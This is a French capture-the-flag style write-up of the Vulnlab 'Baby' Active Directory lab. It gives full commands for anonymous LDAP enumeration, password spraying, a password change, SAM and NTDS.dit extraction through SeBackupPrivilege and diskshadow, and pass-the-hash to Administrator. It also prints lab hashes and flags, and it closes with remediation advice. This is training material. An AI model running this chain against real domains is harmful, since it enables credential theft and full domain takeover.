# Baby

| Champ       | Valeur           |
|-------------|------------------|
| OS          | Windows          |
| Difficulté  | [à compléter]    |
| Plateforme  | Vulnlab          |
| Date        | 2026-12-15       |
| IP          | 10.129.2.205     |
| Domaine     | baby.vl          |
| DC          | BabyDC.baby.vl   |
| OS build    | 10.0.20348 (Server 2022) |

## Résumé

LDAP anonyme expose les utilisateurs du domaine. Le champ `description` de Teresa Bell contient le password initial `BabyStart123!`. Password spray : seule Caroline Robinson a encore ce password (expire). Changement du password, WinRM via le groupe `it` (Remote Management Users). Caroline est dans Backup Operators avec SeBackupPrivilege : shadow copy + robocopy de NTDS.dit, extraction des hashes, PtH en Administrator.

## Chronologie

### Recon — Nmap full port + service scan

**Objectif :** identifier les ports ouverts et les services.

```bash
nmap -p- --reason --min-rate 10000 10.129.2.205
nmap -p 53,88,135,139,389,445,464,593,636,3268,3269,3389,5985,9389,49426,49664,49669,53550,53551,53560 -sCV 10.129.2.205
```

**Résultat clé :** 20 ports ouverts. Profil typique de DC Windows :
- DNS (53), Kerberos (88), LDAP (389/636/3268/3269), SMB (445), RPC (135/593), RDP (3389), WinRM (5985), ADWS (9389).
- Domaine : `baby.vl`, DC : `BabyDC.baby.vl`, NetBIOS : `BABY`.
- OS : Windows Server 2022 (build 20348).
- SMB signing enabled and required (pas de relay possible).

**Conclusion :** DC standalone. Prochaine étape : enum LDAP anonyme, SMB null session, RID brute.

### Recon — LDAP rootDSE anonyme

**Objectif :** vérifier si LDAP autorise les requêtes anonymes et récupérer les infos de base du domaine.

```bash
ldapsearch -x -H "ldap://10.129.2.205" -s base -b "" "(objectClass=*)" "*" "+"
```

**Résultat clé :**
- Bind anonyme autorisé sur le rootDSE.
- Domain/forest functional level : 7 (Windows Server 2016).
- Base DN : `DC=baby,DC=vl`.
- Naming contexts : `DC=baby,DC=vl`, `CN=Configuration,DC=baby,DC=vl`, `CN=Schema,CN=Configuration,DC=baby,DC=vl`, `DC=DomainDnsZones,DC=baby,DC=vl`, `DC=ForestDnsZones,DC=baby,DC=vl`.

**Conclusion :** LDAP anonyme fonctionne. Tester si on peut enum les objets du domaine (users, groups) sans credentials.

### Recon — LDAP enum anonyme du domaine

**Objectif :** dumper tous les objets du domaine via LDAP anonyme.

```bash
ldapsearch -H "ldap://10.129.2.205" -x -b "DC=BABY,DC=VL"
```

**Résultat clé :**
- 2 OUs custom : `dev` et `it`.
- Groupe `it` est membre de `Remote Management Users` (WinRM).
- **Teresa Bell** (OU=it) : champ `description` = `Set initial password to BabyStart123!`
- Utilisateurs extraits : voir `pentest/users.txt`.
- Credentials : voir `pentest/creds.txt`.

**Utilisateurs du domaine :**

| sAMAccountName      | OU  | Groupe | Note |
|---------------------|-----|--------|------|
| Jacqueline.Barnett  | dev | dev    |      |
| Ashley.Webb         | dev | dev    |      |
| Hugh.George         | dev | dev    |      |
| Leonard.Dyer        | dev | dev    |      |
| Ian.Walker          | dev | dev    |      |
| Connor.Wilkinson    | it  | it     |      |
| Joseph.Hughes       | it  | it     |      |
| Kerry.Wilson        | it  | it     |      |
| Teresa.Bell         | it  | it     | password in description |
| Caroline.Robinson   | it  | it     |      |

**Conclusion :** password initial dans le champ description. Le groupe `it` a WinRM. Tester `BabyStart123!` sur tous les users (password spray).

### Foothold — Password spray SMB

**Objectif :** tester le password initial sur tous les comptes du domaine.

```bash
nxc smb 10.129.2.205 -u users.txt -p 'BabyStart123!' --continue-on-success
```

**Résultat clé :**
- Tous les comptes : `STATUS_LOGON_FAILURE` sauf **Caroline.Robinson** : `STATUS_PASSWORD_MUST_CHANGE`.
- Le password `BabyStart123!` est valide pour Caroline.Robinson mais doit etre change avant utilisation.

**Conclusion :** il faut changer le password de Caroline.Robinson via SMB ou RPC pour pouvoir s'authentifier.

### Foothold — Changement de password + WinRM

**Objectif :** changer le password expire puis se connecter via WinRM.

```bash
nxc smb 10.129.2.205 -u 'Caroline.Robinson' -p 'BabyStart123!' -M change-password -o NEWPASS=hacker123!
evil-winrm -u 'Caroline.Robinson' -p 'hacker123!' -i '10.129.2.205'
```

**Résultat :** shell WinRM obtenu en tant que `Caroline.Robinson` (membre du groupe `it`, lui-meme membre de `Remote Management Users`).

**User flag :** `f319c26044bd1835f2ac29100147799a`

### Privesc — Dump des hives SAM/SYSTEM

**Objectif :** extraire les hashes locaux via les ruches registre.

```powershell
reg save HKLM\SAM C:\Temp\sam.hive
reg save HKLM\SYSTEM C:\Temp\system.hive
```

```
download "C:/Temp/sam.hive"
download "C:/Temp/system.hive"
```

**Résultat :** hives exfiltrees.

```bash
secretsdump -sam sam.hive -system system.hive LOCAL
```

**Hashes locaux :**
- `Administrator:500:aad3b435b51404eeaad3b435b51404ee:8d992faed38128ae85e95fa35868bb43`
- Guest et DefaultAccount : hash vide (desactives).

**Note :** ce hash est celui du DSRM (SAM locale du DC), pas le compte AD Administrator. PtH echoue sur WinRM.

### Privesc — SeBackupPrivilege + shadow copy NTDS.dit

**Objectif :** exploiter `SeBackupPrivilege` (groupe Backup Operators) pour dumper NTDS.dit.

**Privileges de Caroline.Robinson :**
- Membre de `BUILTIN\Backup Operators`
- `SeBackupPrivilege` et `SeRestorePrivilege` enabled.

**Methode :** diskshadow pour creer une shadow copy (le fichier NTDS.dit est verrouille), puis robocopy en mode backup.

```powershell
# Creer le script diskshadow (encodage ASCII obligatoire)
$lines = @("set context persistent nowriters", "set metadata C:\Temp\meta.cab", "add volume C: alias cdrive", "create", "expose %cdrive% Z:")
[System.IO.File]::WriteAllLines("C:\Temp\ds.txt", $lines)

# Executer diskshadow
diskshadow /s C:\Temp\ds.txt

# Copier NTDS.dit depuis la shadow copy
robocopy /B Z:\Windows\NTDS C:\Temp ntds.dit
```

**Résultat :** `ntds.dit` copie dans `C:\Temp`. Exfiltration via smbclient puis extraction :

```bash
secretsdump -sam sam.hive -system system.hive -ntds ntds.dit LOCAL
```

**Hash domain Administrator :** `ee4457ae59f1e3fbd764e33d9cef123d`

Tous les hashes du domaine extraits (voir `pentest/creds.txt`).

### Privesc — Pass-the-Hash Administrator

```bash
evil-winrm -i 10.129.2.205 -u 'Administrator' -H 'ee4457ae59f1e3fbd764e33d9cef123d'
```

**Root flag :** `a09ccba1e9f03ff763c9ae0a4c9da738`

## Impasses

[aucune pour l'instant]

## Vulnérabilités / misconfigurations exploitées

1. **LDAP anonyme autorise sur le domaine** — permet l'enumeration complete des objets AD sans credentials.
2. **Password dans le champ description** — le password initial `BabyStart123!` est stocke en clair dans l'attribut `description` de Teresa Bell.
3. **Password expire non change** — Caroline Robinson n'a jamais change son password initial.
4. **Backup Operators avec WinRM** — le groupe `it` est dans Remote Management Users, et Caroline est dans Backup Operators, ce qui donne SeBackupPrivilege sur un DC.

## Remédiation

1. Desactiver le bind LDAP anonyme ou restreindre les attributs exposes.
2. Ne jamais stocker de passwords dans les champs description. Utiliser un processus de provisioning securise.
3. Forcer le changement de password au premier logon ET expirer les comptes inactifs.
4. Retirer les comptes non-admin de Backup Operators. Separer les privileges WinRM des privileges backup.

## Leçons

- Toujours verifier le champ `description` des objets LDAP : c'est un classique pour les passwords oublies.
- `STATUS_PASSWORD_MUST_CHANGE` = password valide, exploitable apres changement.
- Sur un DC, le hash SAM Administrator est le DSRM, pas le compte domain. Il faut NTDS.dit pour le hash domain.
- SeBackupPrivilege + diskshadow + robocopy /B = dump NTDS.dit sans droits DCSync.
- diskshadow exige un script en ASCII ; `Out-File` PowerShell ecrit en UTF-16 par defaut et corrompt le parsing.
